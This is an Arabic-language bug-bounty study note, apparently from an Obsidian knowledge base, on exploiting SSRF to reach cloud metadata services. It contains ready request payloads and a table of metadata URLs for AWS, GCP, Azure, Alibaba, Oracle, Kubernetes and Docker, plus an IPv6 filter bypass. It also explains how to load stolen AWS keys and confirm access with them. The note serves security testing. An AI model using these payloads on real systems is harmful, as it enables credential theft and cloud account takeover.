> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/01-ssrf/README|📁 01-ssrf]]

---

# ☁️ استهداف بيانات السحابة التعريفية (Cloud Metadata 169.254.169.254)

> **المرحلة**: 07.1 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000

---

## ⚡ فحص سريع في 60 ثانية (Burp Suite)
إذا وجدت معامل رابط مثل:
`url=`, `image_url=`, `avatar=`, `callback=`, `webhook=`, `feed=`, `pdf_url=`

استبدل القيمة برابط الميتاداتا السحابي:

### 1. بيئات Amazon AWS (IMDSv1):
```http
POST /api/generate-pdf HTTP/1.1
Host: target.com

{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```
إذا عاد السيرفر باسم الدور، اطلبه مباشرة لسحب مفاتيح `AccessKeyId`, `SecretAccessKey`, `Token` والسيطرة الكاملة على حساب الـ AWS!

### 2. بيئات Google Cloud Platform (GCP):
```http
{"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"}
```
(قد تتطلب ترويسة `Metadata-Flavor: Google` إذا أمكن حقن الترويسات).

### 3. بيئات DigitalOcean:
```http
{"url": "http://169.254.169.254/metadata/v1.json"}
```


---

## 🔍 1. الاستطلاع الموجه لثغرة SSRF: أين تجدها في أي تطبيق؟

ابحث عن أي ميزة تطلب من السيرفر جلب محتوى من الإنترنت أو التواصل مع خادم آخر:
1. **رفع صورة البروفايل أو الشعار عبر رابط (Import Avatar from URL)**.
2. **إعدادات الـ Webhooks والتكاملات (Slack, Discord, GitHub, Jira Webhooks)**.
3. **معاينة الروابط في الدردشة والتعليقات (Link Preview / OpenGraph Scraper)** — عندما تكتب رابطاً في شات الموقع فيقوم السيرفر بجلبه لعرض عنوان وصورة الصفحة!
4. **استيراد البيانات من رابط (Import CSV / XML / RSS Feed from URL)**.
5. **أدوات فحص المواقع وتحويل الـ PDF / Screenshots**.
6. **أمر استخراج معاملات SSRF من الروابط المجمعة**:
   ```bash
   grep -Ei "(\?|\&)(url|uri|link|src|source|dest|redirect|Callback|webhook|out|view|to|image_url|feed|host|port|domain|load|fetch|proxy)=" all_urls_clean.txt > ssrf_targets.txt
   ```

---

## 💥 2. قاموس مسارات ميتاداتا السحابة الكامل (All Cloud Providers Metadata)

| المزود السحابي | الرابط الذهبي لاستخراج المفاتيح والبيانات السرية | ملاحظات مهمة |
|---|---|---|
| **Amazon AWS (IMDSv1)** | `http://169.254.169.254/latest/meta-data/iam/security-credentials/`<br>`http://169.254.169.254/latest/user-data/` | مسار `user-data` غالباً ما يحتوي على سكريبت تشغيل السيرفر وبداخله كلمات سر صريحة! |
| **Amazon AWS (IPv6)** | `http://[fd00:ec2::254]/latest/meta-data/` | يتجاوز الفلاتر التي تحظر الـ IPv4 `169.254.169.254` فقط! |
| **Google Cloud (GCP)** | `http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=text`<br>`http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token` | v1beta1 لا تحتاج لترويسة في الأنظمة القديمة: `http://metadata.google.internal/computeMetadata/v1beta1/` |
| **Microsoft Azure** | `http://169.254.169.254/metadata/instance?api-version=2021-02-01`<br>`http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | يتطلب ترويسة `Metadata: true` |
| **Alibaba Cloud** | `http://100.100.100.200/latest/meta-data/`<br>`http://100.100.100.200/latest/meta-data/ram/security-credentials/` | لا يحتاج لأي ترويسات خاصة! |
| **Oracle Cloud** | `http://169.254.169.254/opc/v1/instance/` | مباشر بدون ترويسات في الإصدار الأول |
| **Kubernetes / Docker** | `https://kubernetes.default.svc/api/v1/namespaces/default/secrets`<br>`http://127.0.0.1:2375/containers/json` | منفذ Docker API غير المحمي `2375` يمنحك RCE فوري! |

---

## 🛠️ 3. كيف تستفيد من مفاتيح AWS المسروقة لإثبات الخطورة القصوى (PoC)؟

عندما تسحب `AccessKeyId` و `SecretAccessKey` و `Token` من رابط الميتاداتا، لا تقم بتعديل أو حذف أي شيء في حساب الشركة، بل نفذ أمر `sts get-caller-identity` فقط لإثبات السيطرة في التقرير:

```bash
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="wJalrXUtnFEMI..."
export AWS_SESSION_TOKEN="IQoJb3JpZ2luX2Vj..."

# أمر آمن تماماً يثبت هويتك وصلاحياتك داخل سحابة الشركة
aws sts get-caller-identity
```
